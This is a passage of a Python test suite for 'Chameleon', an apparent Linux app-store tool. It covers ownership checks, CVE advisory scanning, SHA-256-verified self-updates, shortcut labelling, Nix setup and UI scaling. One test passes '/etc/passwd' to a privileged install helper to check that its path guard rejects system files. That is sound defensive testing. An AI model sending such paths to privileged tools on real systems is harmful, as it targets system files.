            "flatpak", "Mozilla", "Mozilla", "https://flathub.org/apps/org.mozilla.firefox", "flathub", verified=True
        )
        self.assertEqual(ost_fv, "verified_upstream")
        self.assertFalse(mis_fv)

        ost_fu, mis_fu, *_ = security_cve.assess_package_ownership(
            "flatpak", "Flathub Community", "Discord Inc.", "https://flathub.org/apps/com.discordapp.Discord", "flathub", verified=False
        )
        self.assertEqual(ost_fu, "different_owner")
        self.assertTrue(mis_fu)

        ost_ai, mis_ai, *_ = security_cve.assess_package_ownership(
            "appimage", "ivan-hc", "mozilla.org", "https://github.com/ivan-hc/Firefox-appimage"
        )
        self.assertEqual(ost_ai, "different_owner")
        self.assertTrue(mis_ai)

        # 6. Verify Qt6 headless UI renders owner-mismatch tile, provenance card & Updates news banner
        from PyQt6.QtWidgets import QApplication, QLabel
        from chameleon.ui import ChameleonMainWindow, StoreAppTile

        app = QApplication.instance() or QApplication([])
        win = ChameleonMainWindow()
        aur_item.last_updated = "2026-12-22 (3d ago)"
        aur_item.repo_maintainer = "dcelasun"
        aur_item.upstream_author = "visualstudio.com"
        aur_item.owner_mismatch = True
        aur_item.extra["security_report"] = security_cve.SecurityReport(
            package="visual-studio-code-bin",
            version="1.151.1-2",
            source_type="aur",
            severity="MEDIUM",
            urgency_title="Caution — Different Owner",
            urgency_guidance="Packaged on AUR by dcelasun.",
            repo_findings=aur_res["findings"],
            repo_news=[{"title": "Manual intervention required for foo", "url": "https://archlinux.org/news/foo/", "date": "2026-12-20", "source": "Arch / AUR News"}],
            last_updated="2026-12-22 (3d ago)",
            last_updated_days=3,
            repo_maintainer="dcelasun",
            upstream_author="visualstudio.com",
            ownership_status="different_owner",
            ownership_note="Different owner: packaged on AUR by 'dcelasun', which differs from upstream 'visualstudio.com'.",
        )
        tile = StoreAppTile(aur_item)
        tile_texts = [l.text() for l in tile.findChildren(QLabel)]
        self.assertTrue(any("3rd-Party" in t for t in tile_texts))
        self.assertTrue(any("2026-12-22" in t for t in tile_texts))

        win._render_detail_view(aur_item)
        det_texts = [l.text() for l in win.detail_inner.findChildren(QLabel)]
        self.assertTrue(any("LAST UPDATED" in t for t in det_texts))
        self.assertTrue(any("Different Owner" in t for t in det_texts))
        self.assertTrue(any("Manual intervention required" in t for t in det_texts))

        win._on_updates_checked(
            [],
            [{"title": "Arch News: glibc 2.42 upgrade notice", "url": "https://archlinux.org/news/glibc/", "date": "2026-12-21", "source": "Arch / AUR News"}],
        )
        self.assertFalse(win.updates_news_card.isHidden())

        # 7. Verify pacman out-of-sync .db/.db.sig detection & cleanup_duplicate_appimages kwarg
        with tempfile.TemporaryDirectory() as sdir_s:
            sdir = Path(sdir_s)
            good_db = sdir / "cachyos-core-v3.db"
            good_sig = sdir / "cachyos-core-v3.db.sig"
            bad_db = sdir / "cachyos-v3.db"
            bad_sig = sdir / "cachyos-v3.db.sig"
            for f in (good_db, good_sig, bad_db, bad_sig):
                f.write_bytes(b"data")
            os.utime(good_db, (1766600000, 1766600000))
            os.utime(good_sig, (1766600000, 1766600010))
            os.utime(bad_db, (1766600000, 1766600000))
            os.utime(bad_sig, (1766625000, 1766625000))  # ~7h skew
            bad_list = backends.detect_corrupted_pacman_sync_dbs(sync_dir=sdir)
            self.assertEqual(bad_list, ["cachyos-v3"])

        import inspect
        sig = inspect.signature(appimage_engine.cleanup_duplicate_appimages)
        self.assertIn("permanent_delete", sig.parameters)

        # 8. Verify Installed-System Security Advisories Scanner (CVE scores + Distro/Base-Distro filtering + GUI page)
        fake_installed = [
            {"name": "openssl", "display_name": "openssl", "version": "3.2.0-1", "source_type": "pacman", "install_ref": "openssl"},
            {"name": "firefox", "display_name": "firefox", "version": "134.0-1", "source_type": "pacman", "install_ref": "firefox"},
            {"name": "curl", "display_name": "curl", "version": "8.11.0-1", "source_type": "pacman", "install_ref": "curl"},
        ]
        fake_arch_groups = [
            {
                "name": "AVG-9001",
                "packages": ["openssl"],
                "status": "Fixed",
                "severity": "Critical",
                "fixed": "3.3.1-1",  # installed 3.2.0-1 < 3.3.1-1 -> MUST FLAG!
                "issues": ["CVE-2026-9001"],
                "type": "arbitrary code execution",
            },
            {
                "name": "AVG-9002",
                "packages": ["curl"],
                "status": "Fixed",
                "severity": "High",
                "fixed": "8.10.0-1",  # installed 8.11.0-1 >= 8.10.0-1 -> ALREADY PATCHED, MUST SKIP!
                "issues": ["CVE-2026-9002"],
                "type": "buffer overflow",
            },
            {
                "name": "AVG-9003",
                "packages": ["not-installed-pkg"],
                "status": "Vulnerable",
                "severity": "Critical",
                "fixed": None,
                "issues": ["CVE-2026-9003"],
                "type": "privilege escalation",
            },
        ]
        fake_osv = {
            "firefox": [
                security_cve.CveAdvisory("CVE-2026-7777", 8.8, "HIGH", "Use-after-free in Gecko", "https://osv.dev/CVE-2026-7777")
            ]
        }
        fake_feed = [
            {"title": "Manual intervention required for openssl 3.3 upgrade", "url": "https://archlinux.org/news/openssl/", "date": "2026-12-25", "source": "Arch Linux News (Base Distro)"},
            {"title": "Unrelated blog post about wallpaper contest", "url": "https://archlinux.org/news/wall/", "date": "2026-12-24", "source": "Arch Linux News (Base Distro)"},
        ]
        audit = security_cve.scan_installed_security_advisories(
            installed_override=fake_installed,
            arch_groups_override=fake_arch_groups,
            osv_hits_override=fake_osv,
            distro_feed_override=fake_feed,
        )
        self.assertEqual(audit.scanned_packages, 3)
        self.assertEqual(audit.counts["CRITICAL"], 1)
        self.assertEqual(audit.counts["HIGH"], 1)
        adv_pkgs = [a.package for a in audit.installed_advisories]
        self.assertEqual(adv_pkgs, ["openssl", "firefox"])  # curl skipped (already >= fixed), not-installed skipped!
        self.assertTrue(any(d.id == "AVG-9001" and "openssl" in d.matched_installed_pkgs for d in audit.distro_advisories))
        self.assertTrue(any("openssl 3.3" in d.title for d in audit.distro_advisories))
        self.assertFalse(any("wallpaper" in d.title for d in audit.distro_advisories))

        # Verify GUI Security Advisories page renders KPI cards, table rows & nav badge
        self.assertIn("security", win.nav_buttons)
        win._on_security_scan_done(audit)
        self.assertEqual(win._sec_kpi_labels["CRITICAL"].text(), "1")
        self.assertEqual(win._sec_kpi_labels["HIGH"].text(), "1")
        self.assertEqual(win.sec_apps_table.rowCount(), 2)
        self.assertIn("(2)", win.nav_buttons["security"].text())
        win.close()

    def test_self_update_version_asset_matching_sha256_and_gui(self):
        import hashlib
        import subprocess
        from unittest import mock
        from chameleon import self_update as su

        # 1. Version parsing & ordering
        self.assertTrue(su.is_newer_version("0.8.3-BETA-20261226", "0.8.2-BETA-20261226"))
        self.assertTrue(su.is_newer_version("chameleon-v0.8.3-BETA-20261227", "0.8.3-BETA-20261226"))
        self.assertTrue(su.is_newer_version("0.8.3", "0.8.3-BETA-20261226"))
        self.assertFalse(su.is_newer_version("0.8.3-BETA-20261226", "0.8.3-BETA-20261226"))
        self.assertFalse(su.is_newer_version("0.8.1-BETA-20261225", "0.8.2-BETA-20261226"))

        # 2. Zero-rate-limit Atom feed & expanded_assets HTML parsing
        fake_atom = """<?xml version="1.0" encoding="UTF-8"?>
        <feed xmlns="http://www.w3.org/2005/Atom">
          <entry><link rel="alternate" href="https://github.com/rinkydinkyproject/ImagineOS/releases/tag/migration-v1.0.0-BETA-20261226"/></entry>
          <entry><link rel="alternate" href="https://github.com/rinkydinkyproject/ImagineOS/releases/tag/chameleon-v0.8.3-BETA-20261226"/></entry>
          <entry><link rel="alternate" href="https://github.com/rinkydinkyproject/ImagineOS/releases/tag/chameleon-v0.8.2-BETA-20261226"/></entry>
        </feed>"""
        tags = su.parse_chameleon_tags_from_atom(fake_atom)
        self.assertEqual([t[0] for t in tags], ["chameleon-v0.8.3-BETA-20261226", "chameleon-v0.8.2-BETA-20261226"])

        fake_html = """
        <a href="/rinkydinkyproject/ImagineOS/releases/download/chameleon-v0.8.3-BETA-20261226/chameleon-installer-0.8.3.20261226-1-any.pkg.tar.zst">arch</a>
        <a href="/rinkydinkyproject/ImagineOS/releases/download/chameleon-v0.8.3-BETA-20261226/chameleon-installer_0.8.3.beta.20261226-1_all.deb">deb</a>
        <a href="/rinkydinkyproject/ImagineOS/releases/download/chameleon-v0.8.3-BETA-20261226/chameleon-installer-fedora-0.8.3.20261226-1.noarch.rpm">fed</a>
        <a href="/rinkydinkyproject/ImagineOS/releases/download/chameleon-v0.8.3-BETA-20261226/imagineos-chameleon-0.8.3.20261226-1.noarch.rpm">suse</a>
        <a href="/rinkydinkyproject/ImagineOS/releases/download/chameleon-v0.8.3-BETA-20261226/chameleon-installer-0.8.3_beta20261226-noarch-1_imos.txz">slack</a>
        <a href="/rinkydinkyproject/ImagineOS/releases/download/chameleon-v0.8.3-BETA-20261226/chameleon-installer-0.8.3_beta20261226.tar.gz">tar</a>
        <a href="/rinkydinkyproject/ImagineOS/releases/download/chameleon-v0.8.3-BETA-20261226/SHA256SUMS.txt">sums</a>
        """
        assets = su.parse_assets_from_expanded_html(fake_html, "chameleon-v0.8.3-BETA-20261226")
        self.assertEqual(len(assets), 7)

        expected_map = {
            "arch": ("arch_pkg", ".pkg.tar.zst"),
            "debian": ("deb", ".deb"),
            "fedora": ("fedora_rpm", "fedora-"),
            "opensuse": ("opensuse_rpm", "imagineos-chameleon-"),
            "slackware": ("slackware_txz", ".txz"),
            "gentoo": ("tarball", ".tar.gz"),
            "unknown_linux": ("tarball", ".tar.gz"),
        }
        for fam, (exp_kind, needle) in expected_map.items():
            a, kind, sha = su.select_release_asset_for_distro(assets, fam)
            self.assertIsNotNone(a, f"Missing asset for {fam}")
            self.assertEqual(kind, exp_kind)
            self.assertIn(needle, a["name"])
            self.assertTrue(sha.endswith("/SHA256SUMS.txt"))

        # 3. SHA-256 verification (including GitHub ~ -> . filename normalization & tamper rejection)
        payload = b"chameleon-release-test-bytes"
        good_hex = hashlib.sha256(payload).hexdigest()
        sums_txt = f"{good_hex}  chameleon-installer_0.8.3~beta.20261226-1_all.deb\n"
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / "chameleon-installer_0.8.3.beta.20261226-1_all.deb"
            p.write_bytes(payload)
            ok_v, msg_v = su.verify_sha256_against_sums(p, p.name, sums_txt)
            self.assertTrue(ok_v, msg_v)
            p.write_bytes(b"corrupted-payload")
            bad_v, msg_bad = su.verify_sha256_against_sums(p, p.name, sums_txt)
            self.assertFalse(bad_v)
            self.assertIn("mismatch", msg_bad.lower())

        # 4. End-to-end perform_chameleon_self_update with mocked download + privileged runner
        captured_cmds: list[list[str]] = []
        staged_seen: list[Path] = []

        def _fake_download(url, dest, **_kw):
            Path(dest).write_bytes(payload)

        def _fake_runner(cmd, **_kw):
            captured_cmds.append(list(cmd))
            staged_seen.append(Path(cmd[3]))
            self.assertTrue(Path(cmd[3]).is_file())
            return 0

        fake_info = su.SelfUpdateInfo(
            current_version="0.8.2-BETA-20261226",
            latest_version="0.8.3-BETA-20261226",
            latest_tag="chameleon-v0.8.3-BETA-20261226",
            update_available=True,
            release_url="https://github.com/rinkydinkyproject/ImagineOS/releases/tag/chameleon-v0.8.3-BETA-20261226",
            asset_name="chameleon-installer_0.8.3.beta.20261226-1_all.deb",
            asset_url="https://example.invalid/chameleon.deb",
            asset_kind="deb",
            sha256_url="https://example.invalid/SHA256SUMS.txt",
            distro_family="debian",
        )
        with mock.patch.object(su, "_download_file", side_effect=_fake_download), \
             mock.patch.object(su, "_http_get_text", return_value=sums_txt):
            ok_su, msg_su, needs_restart = su.perform_chameleon_self_update(
                info=fake_info,
                privileged_runner=_fake_runner,
                pkg_helper_path="/usr/lib/chameleon-installer/chameleon-pkg-helper",
            )
        self.assertTrue(ok_su, msg_su)
        self.assertTrue(needs_restart)
        self.assertEqual(len(captured_cmds), 1)
        self.assertEqual(captured_cmds[0][1], "self-update-install")
        self.assertEqual(captured_cmds[0][2], "debian")
        self.assertTrue(captured_cmds[0][3].startswith("/tmp/chameleon-self-update-"))
        self.assertFalse(staged_seen[0].exists(), "Staging file must be cleaned up after install")

        # 5. chameleon-pkg-helper strict path guard rejects paths outside /tmp/chameleon-self-update-*
        helper = Path(__file__).resolve().parent.parent / "bin" / "chameleon-pkg-helper"
        res = subprocess.run([str(helper), "self-update-install", "arch", "/etc/passwd"], capture_output=True, text=True)
        self.assertEqual(res.returncode, 2)
        self.assertIn("Refusing self-update-install", res.stderr)

        # 6. Headless Qt6 GUI displays self-update banner & updates sidebar button
        os.environ["QT_QPA_PLATFORM"] = "offscreen"
        from PyQt6.QtWidgets import QApplication
        from chameleon.ui import ChameleonMainWindow

        app = QApplication.instance() or QApplication([])
        win = ChameleonMainWindow()
        win._on_self_update_checked(fake_info, manual=False)
        self.assertFalse(win.self_update_banner.isHidden())
        self.assertIn("0.8.3-BETA-20261226", win.self_update_lbl.text())
        self.assertIn("0.8.3-BETA-20261226", win.btn_self_upd_sb.text())
        win.close()

    def test_shortcut_labels_fpak_aimg_apply_restore_and_dialog(self):
        from chameleon import shortcut_labels as sl

        # 1. Suffix formatting is idempotent and never double-tags
        self.assertEqual(sl.format_labeled_name("OBS Studio", "flatpak"), "OBS Studio FPAK")
        self.assertEqual(sl.format_labeled_name("OBS Studio FPAK", "flatpak"), "OBS Studio FPAK")
        self.assertEqual(sl.format_labeled_name("OBS Studio (Flatpak)", "flatpak"), "OBS Studio FPAK")
        self.assertEqual(sl.format_labeled_name("ArtCraft Launcher", "appimage"), "ArtCraft Launcher AIMG")
        self.assertEqual(sl.format_labeled_name("ArtCraft Launcher AIMG", "appimage"), "ArtCraft Launcher AIMG")

        # 2. Rewrite preserves [Desktop Action ...] sections & labels localized Name[xx]=
        sample_fp = (
            "[Desktop Entry]\n"
            "Type=Application\n"
            "Name=OBS Studio\n"
            "Name[fr]=OBS Studio\n"
            "Exec=/usr/bin/flatpak run com.obsproject.Studio\n"
            "X-Flatpak=com.obsproject.Studio\n"
            "\n"
            "[Desktop Action NewScene]\n"
            "Name=New Scene\n"
            "Exec=/usr/bin/flatpak run com.obsproject.Studio --scene\n"
        )
        sample_ai = (
            "[Desktop Entry]\n"
            "Type=Application\n"
            "Name=Obsidian\n"
            'Exec="/home/user/Applications/Obsidian.AppImage" %U\n'
            "Icon=obsidian\n"
        )
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            fp_export = root / "flatpak_exports"
            user_apps = root / "user_apps"
            desk_dir = root / "Desktop"
            sys_apps = root / "sys_apps"
            for d in (fp_export, user_apps, desk_dir, sys_apps):
                d.mkdir(parents=True)

            (fp_export / "com.obsproject.Studio.desktop").write_text(sample_fp, encoding="utf-8")
            (user_apps / "gearlever_obsidian.desktop").write_text(sample_ai, encoding="utf-8")
            (desk_dir / "Obsidian.desktop").write_text(sample_ai, encoding="utf-8")

            cands = sl.scan_shortcuts_for_labeling(
                user_apps_dir=user_apps,
                desktop_dir=desk_dir,
                flatpak_export_dirs=[fp_export],
                system_apps_dir=sys_apps,
            )
            self.assertEqual(len(cands), 3)
            kinds = {(c.kind, c.location, c.new_name) for c in cands}
            self.assertIn(("flatpak", "App Menu", "OBS Studio FPAK"), kinds)
            self.assertIn(("appimage", "App Menu", "Obsidian AIMG"), kinds)
            self.assertIn(("appimage", "Desktop", "Obsidian AIMG"), kinds)

            # Apply labels -> creates user XDG override for system Flatpak & edits AppImages in place
            res = sl.apply_shortcut_labels(cands, user_apps_dir=user_apps)
            self.assertEqual(res["updated"], 3)
            self.assertEqual(res["errors"], 0)

            fp_override = (user_apps / "com.obsproject.Studio.desktop").read_text(encoding="utf-8")
            self.assertIn("Name=OBS Studio FPAK\n", fp_override)
            self.assertIn("Name[fr]=OBS Studio FPAK\n", fp_override)
            self.assertIn("Name=New Scene\n", fp_override)  # Desktop Action untouched!
            self.assertIn("X-Chameleon-Shortcut-Tagged=FPAK\n", fp_override)
            # Upstream flatpak export file itself was NEVER modified (no root needed!)
            self.assertIn("Name=OBS Studio\n", (fp_export / "com.obsproject.Studio.desktop").read_text(encoding="utf-8"))

            ai_txt = (user_apps / "gearlever_obsidian.desktop").read_text(encoding="utf-8")
            self.assertIn("Name=Obsidian AIMG\n", ai_txt)
            self.assertIn("X-Chameleon-Orig-Name=Obsidian\n", ai_txt)

            # Re-scanning finds 0 unlabeled shortcuts (100% idempotent!)
            again = sl.scan_shortcuts_for_labeling(
                user_apps_dir=user_apps,
                desktop_dir=desk_dir,
                flatpak_export_dirs=[fp_export],
                system_apps_dir=sys_apps,
            )
            self.assertEqual(again, [])

            # Headless Qt6 ShortcutLabelDialog renders candidate table cleanly
            os.environ["QT_QPA_PLATFORM"] = "offscreen"
            from PyQt6.QtWidgets import QApplication
            from chameleon.ui import ShortcutLabelDialog

            _app = QApplication.instance() or QApplication([])
            dlg = ShortcutLabelDialog(cands)
            self.assertEqual(dlg.tbl.rowCount(), 3)
            self.assertEqual(dlg.tbl.item(0, 3).text(), "OBS Studio FPAK")
            dlg.close()

            # Restore reverts AppImages in-place and deletes Flatpak override cleanly!
            rest = sl.restore_shortcut_labels(
                user_apps_dir=user_apps,
                desktop_dir=desk_dir,
                flatpak_export_dirs=[fp_export],
                system_apps_dir=sys_apps,
            )
            self.assertEqual(rest["restored"], 3)
            self.assertEqual(rest["removed_overrides"], 1)
            self.assertFalse((user_apps / "com.obsproject.Studio.desktop").exists())
            self.assertIn("Name=Obsidian\n", (user_apps / "gearlever_obsidian.desktop").read_text(encoding="utf-8"))
            self.assertNotIn("X-Chameleon-Shortcut-Tagged", (user_apps / "gearlever_obsidian.desktop").read_text(encoding="utf-8"))

    def test_nixos_backend_and_non_nixos_nix_shortcut_labeling(self):
        from chameleon import nix_backend as nb
        from chameleon import self_update as su
        from chameleon import shortcut_labels as sl

        # 1. Online Nixpkgs search parsing
        fake_hits = [
            {
                "package_attr_name": "blender",
                "package_pname": "blender",
                "package_pversion": "4.3.2",
                "package_description": "3D Creation/Animation/Publishing System",
                "package_homepage": ["https://www.blender.org"],
                "package_license_set": ["GPL-3.0-or-later"],
                "package_maintainers_set": ["NixOS Maintainer"],
            }
        ]
        items = nb.search_nix("blender", online_override=fake_hits)
        self.assertEqual(len(items), 1)
        self.assertEqual(items[0].source_type, "nix")
        self.assertEqual(items[0].install_ref, "blender")
        self.assertEqual(items[0].version, "4.3.2")

        # 2. Cross-distro Nix setup command builders
        det_cmd = " ".join(nb.build_nix_setup_command("determinate"))
        off_cmd = " ".join(nb.build_nix_setup_command("official"))
        self.assertIn("install.determinate.systems/nix", det_cmd)
        self.assertIn("nixos.org/nix/install", off_cmd)

        # 3. NixOS self-update selects NixOS flake bundle
        fake_assets = [
            {"name": "chameleon-installer-nixos-flake-0.9.0-BETA-20261226.tar.gz", "url": "https://example.invalid/flake.tar.gz"},
            {"name": "chameleon-installer-0.9.0_beta20261226.tar.gz", "url": "https://example.invalid/src.tar.gz"},
            {"name": "SHA256SUMS.txt", "url": "https://example.invalid/SHA256SUMS.txt"},
        ]
        a, kind, _ = su.select_release_asset_for_distro(fake_assets, "nixos")
        self.assertEqual(kind, "nixos_flake")
        self.assertIn("nixos-flake", a["name"])

        # 4. Non-NixOS appends 'NIX' to Nix shortcuts; native NixOS does NOT!
        sample_nix = (
            "[Desktop Entry]\n"
            "Type=Application\n"
            "Name=Blender\n"
            "Exec=/nix/store/abc123-blender-4.3.2/bin/blender %f\n"
            "Icon=blender\n"
        )
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            nix_exp = root / "nix_apps"
            user_apps = root / "user_apps"
            nix_exp.mkdir()
            user_apps.mkdir()
            (nix_exp / "blender.desktop").write_text(sample_nix, encoding="utf-8")

            # On native NixOS -> Nix apps are native, MUST NOT be labeled 'NIX'
            cands_nixos = sl.scan_shortcuts_for_labeling(
                user_apps_dir=user_apps,
                desktop_dir=root / "no_desk",
                flatpak_export_dirs=[],
                nix_export_dirs=[nix_exp],
                system_apps_dir=root / "no_sys",
                is_nixos_override=True,
            )
            self.assertEqual(cands_nixos, [])

            # On non-NixOS (ImagineOS, Arch, Debian, Fedora, etc.) -> MUST label 'Blender NIX'!
            labeled = sl.label_installed_nix_apps(
                user_apps_dir=user_apps,
                nix_export_dirs=[nix_exp],
                is_nixos_override=False,
            )
            self.assertEqual(labeled, 1)
            ov = (user_apps / "blender.desktop").read_text(encoding="utf-8")
            self.assertIn("Name=Blender NIX\n", ov)
            self.assertIn("X-Chameleon-Shortcut-Tagged=NIX\n", ov)
            self.assertIn("X-Chameleon-Orig-Name=Blender\n", ov)

            # Pruning after Nix uninstall removes the orphaned NIX override
            (nix_exp / "blender.desktop").unlink()
            pruned = sl.prune_orphaned_shortcut_overrides(
                user_apps_dir=user_apps,
                flatpak_export_dirs=[],
                nix_export_dirs=[nix_exp],
                system_apps_dir=root / "no_sys",
            )
            self.assertEqual(pruned, 1)
            self.assertFalse((user_apps / "blender.desktop").exists())

    def test_multi_method_nix_setup_storefront_and_checkbox_repo_catalog(self):
        from chameleon import nix_backend as nb
        from chameleon import repo_catalog as rc

        # 1. Multi-method Nix setup options include Native Package Manager + Official/Determinate installers
        for fam in ("arch", "debian", "fedora", "opensuse", "gentoo"):
            opts = nb.get_nix_install_options(fam)
            ids = [o["id"] for o in opts]
            self.assertIn("native_pkg", ids, f"Missing native_pkg option for {fam}")
            self.assertIn("determinate", ids)
            self.assertIn("official_daemon", ids)
            self.assertIn("official_single", ids)

        # 2. Graphical Nix storefront shelf produces unified AppItems
        shelf = nb.build_nix_storefront_shelf("discover")
        self.assertGreaterEqual(len(shelf), 6)
        self.assertTrue(all(it.source_type == "nix" for it in shelf))
        self.assertTrue(any(it.install_ref == "blender" and it.icon_url for it in shelf))

        # 3. 3rd-party Nix flake search surfaces packages from enabled community flakes
        flake_hits = nb.search_third_party_nix_sources(
            "wine",
            enabled_sources={"nix-gaming": "github:fufexan/nix-gaming", "chaotic": "github:chaotic-cx/nyx"},
        )
        self.assertTrue(any(it.source_type == "nix_flake" and "wine-ge" in it.install_ref for it in flake_hits))

        # 4. Curated checkbox catalog covers Nix sources, distro repos & Flatpak remotes
        cat = rc.get_curated_repo_catalog("arch", allow_remote=False)
        self.assertGreaterEqual(len(cat["nix_sources"]), 8)
        self.assertTrue(any(e.id == "nur" for e in cat["nix_sources"]))
        self.assertTrue(any(e.id == "chaotic-aur" for e in cat["native_repos"]))
        self.assertTrue(any(e.id == "flathub-beta" for e in cat["flatpak_remotes"]))

        # 5. Headless Qt6 NixSetupDialog & CuratedRepoCatalogDialog render cleanly
        os.environ["QT_QPA_PLATFORM"] = "offscreen"
        from PyQt6.QtWidgets import QApplication
        from chameleon.models import get_distro_info
        from chameleon.ui import CuratedRepoCatalogDialog, NixSetupDialog

        _app = QApplication.instance() or QApplication([])
        dinfo = get_distro_info()
        ndlg = NixSetupDialog(dinfo, pending_pkg_name="Blender")
        self.assertGreaterEqual(len(ndlg._radios), 3)
        ndlg.close()

        cdlg = CuratedRepoCatalogDialog(dinfo, existing_native_aliases={"multilib"}, existing_flatpak_remotes={"flathub"})
        self.assertEqual(cdlg.tabs.count(), 3)
        self.assertGreaterEqual(cdlg.tbl_nix.rowCount(), 8)
        self.assertGreaterEqual(cdlg.tbl_fp.rowCount(), 4)
        cdlg.close()

    def test_small_screen_macbook_air_responsive_scaling(self):
        from chameleon.themes import UI_SCALE_LABELS, compute_ui_scale, scale_qss_fonts
        from chameleon.models import AppItem, get_distro_info

        # 1. Scale curve handles MacBook Air 11" (1366x768), 13" (1440x900), Steam Deck (1280x800), and 1080p desktops
        self.assertIn("0.75", UI_SCALE_LABELS)
        self.assertLessEqual(compute_ui_scale(1366, 768, pref="auto"), 0.85)
        self.assertLessEqual(compute_ui_scale(1280, 800, pref="auto"), 0.85)
        self.assertLessEqual(compute_ui_scale(1440, 900, pref="auto"), 0.90)
        self.assertEqual(compute_ui_scale(1920, 1080, pref="auto"), 1.00)
        self.assertEqual(compute_ui_scale(1920, 1080, window_w=1220, window_h=800, pref="auto"), 1.00)
        self.assertEqual(compute_ui_scale(1920, 1080, pref="0.75"), 0.75)

        # 2. QSS scaler scales pill heights and single-value padding cleanly on compact screens
        scaled_qss = scale_qss_fonts(
            "QPushButton { padding: 8px; min-height: 26px; font-size: 10pt; }",
            0.82,
        )
        self.assertIn("font-size: 8.2pt", scaled_qss)
        self.assertIn("min-height: 21px", scaled_qss)
        self.assertIn("padding: 7px;", scaled_qss)

        # 3. Headless Qt6 MacBook Air 11" (1366x768) & 13" (1440x900) layout checks
        os.environ["QT_QPA_PLATFORM"] = "offscreen"
        from PyQt6.QtWidgets import QApplication
        from chameleon.ui import (
            ChameleonMainWindow,
            CuratedRepoCatalogDialog,
            NixSetupDialog,
            ShortcutLabelDialog,
            StoreAppTile,
        )

        _app = QApplication.instance() or QApplication([])
        win = ChameleonMainWindow()
        win.cfg["ui_scale"] = "auto"

        # Simulate 13" MacBook Air (1440x900) with realistic 1320x800 window
        win._screen_w, win._screen_h = 1440, 900
        win.resize(1320, 800)
        win._apply_responsive_scale(force_rerender=True)
        self.assertLessEqual(win._ui_scale, 0.90)
        self.assertLessEqual(win.sidebar.width(), 196)
        self.assertEqual(win._grid_columns(), 2)

        # Collapsing sidebar widens content area enough for 3 columns on 13" MacBook Air
        win._toggle_sidebar()
        self.assertTrue(win.sidebar.isHidden())
        self.assertEqual(win._grid_columns(), 3)
        win._toggle_sidebar()
        self.assertFalse(win.sidebar.isHidden())

        # Simulate 11" MacBook Air (1366x768) with realistic 1280x706 window
        win._screen_w, win._screen_h = 1366, 768
        win.resize(1280, 706)
        win._apply_responsive_scale(force_rerender=True)
        self.assertLessEqual(win._ui_scale, 0.84)
        self.assertLessEqual(win.sidebar.width(), 182)
        self.assertEqual(win._grid_columns(), 2)

        # Compact StoreAppTile uses smaller icon & hides date chip when scale < 0.90
        sample = AppItem(
            id="org.blender.Blender",
            name="Blender Very Long Application Title That Must Elide Cleanly",
            source_type="flatpak",
            source_label="Flathub",
            summary="3D creation suite",
            version="4.3.2",
            rating=4.9,
            downloads_label="5M+",
            last_updated="2026-12-20",
        )
        tile_sm = StoreAppTile(sample, scale=0.82)
        self.assertLessEqual(tile_sm._icon_size, 42)
        # Detail view switches to 3x2 metrics cleanly on compact screens
        win._render_detail_view(sample)

        # Clamped modal dialogs fit cleanly on small screens (no oversized minimum sizes)
        dinfo = get_distro_info()
        for dlg in (
            NixSetupDialog(dinfo, pending_pkg_name="Blender"),
            CuratedRepoCatalogDialog(dinfo, set(), set()),
            ShortcutLabelDialog([]),
        ):
            self.assertLessEqual(dlg.minimumWidth(), 600)
            self.assertLessEqual(dlg.minimumHeight(), 440)
            dlg.close()

        win.close()

    def test_nix_origin_site_repo_and_storefront_icon_resolution(self):
        from chameleon import metadata as md
        from chameleon import nix_backend as nb
        from chameleon import backends as be

        # 1. Origin icon URL derivation: Flathub AppStream CDN, GitHub repo owner PNG, and official website icon
        self.assertEqual(
            md.resolve_origin_icon_url(flathub_id="org.blender.Blender"),
            "https://dl.flathub.org/repo/appstream/x86_64/icons/128x128/org.blender.Blender.png",
        )
        self.assertEqual(
            md.resolve_origin_icon_url(homepage_url="https://github.com/jesseduffield/lazygit"),
            "https://github.com/jesseduffield.png?size=128",
        )
        self.assertEqual(
            md.resolve_origin_icon_url(repo_url="github:fufexan/nix-gaming"),
            "https://github.com/fufexan.png?size=128",
        )
        ghostty_ico = md.resolve_origin_icon_url(homepage_url="https://ghostty.org")
        self.assertIn("ghostty.org", ghostty_ico)
        self.assertTrue(md.is_generic_fallback_icon(ghostty_ico))
        # ICO magic header is accepted by image validator
        self.assertEqual(md._detect_image_ext(b"\x00\x00\x01\x00" + b"\x00" * 20), ".ico")

        # 2. Every single curated Nix storefront item across all 5 sections has BOTH icon_url & homepage_url
        for sec in ("discover", "create", "play", "work", "develop"):
            shelf = nb.build_nix_storefront_shelf(
                sec,
                flathub_icon_map={"org.blender.blender": "https://dl.flathub.org/media/real/blender.png"},
            )
            self.assertGreaterEqual(len(shelf), 6)
            for it in shelf:
                self.assertTrue(it.icon_url.startswith("https://"), f"Missing icon_url for {sec}/{it.install_ref}")
                self.assertTrue(it.homepage_url.startswith("https://"), f"Missing homepage_url for {sec}/{it.install_ref}")
                if it.install_ref == "blender":
                    self.assertEqual(it.icon_url, "https://dl.flathub.org/media/real/blender.png")

        # 3. search_nix derives origin icons from package_homepage (GitHub repos & official project websites)
        hits = nb.search_nix(
            "ghostty",
            online_override=[
                {
                    "package_attr_name": "ghostty",
                    "package_pname": "ghostty",
                    "package_pversion": "1.1.0",
                    "package_description": "Fast GPU-accelerated terminal emulator",
                    "package_homepage": ["https://ghostty.org"],
                },
                {
                    "package_attr_name": "lazygit",
                    "package_pname": "lazygit",
                    "package_pversion": "0.45.0",
                    "package_description": "Simple terminal UI for git commands",
                    "package_homepage": ["https://github.com/jesseduffield/lazygit"],
                },
                {
                    "package_attr_name": "libreoffice-qt6",
                    "package_pname": "libreoffice-qt6",
                    "package_pversion": "25.2",
                    "package_description": "Office suite",
                    "package_homepage": ["https://www.libreoffice.org"],
                },
            ],
        )
        by_attr = {h.install_ref: h for h in hits}
        self.assertIn("ghostty.org", by_attr["ghostty"].icon_url)
        self.assertEqual(by_attr["lazygit"].icon_url, "https://github.com/jesseduffield.png?size=128")
        # Flathub enrichment strips -qt6 suffix and upgrades Nix item to verified Flathub icon
        be._enrich_items_with_flathub(
            hits,
            {"libreoffice": {"app_id": "org.libreoffice.LibreOffice", "icon": "https://dl.flathub.org/media/verified/lo.png", "installs_last_month": 50000}},
        )
        self.assertEqual(by_attr["libreoffice-qt6"].icon_url, "https://dl.flathub.org/media/verified/lo.png")

        # 4. 3rd-party Nix flake search items also get origin repo/app icons & homepages
        flake_hits = nb.search_third_party_nix_sources(
            "wine",
            enabled_sources={"nix-gaming": "github:fufexan/nix-gaming"},
        )
        self.assertTrue(flake_hits)
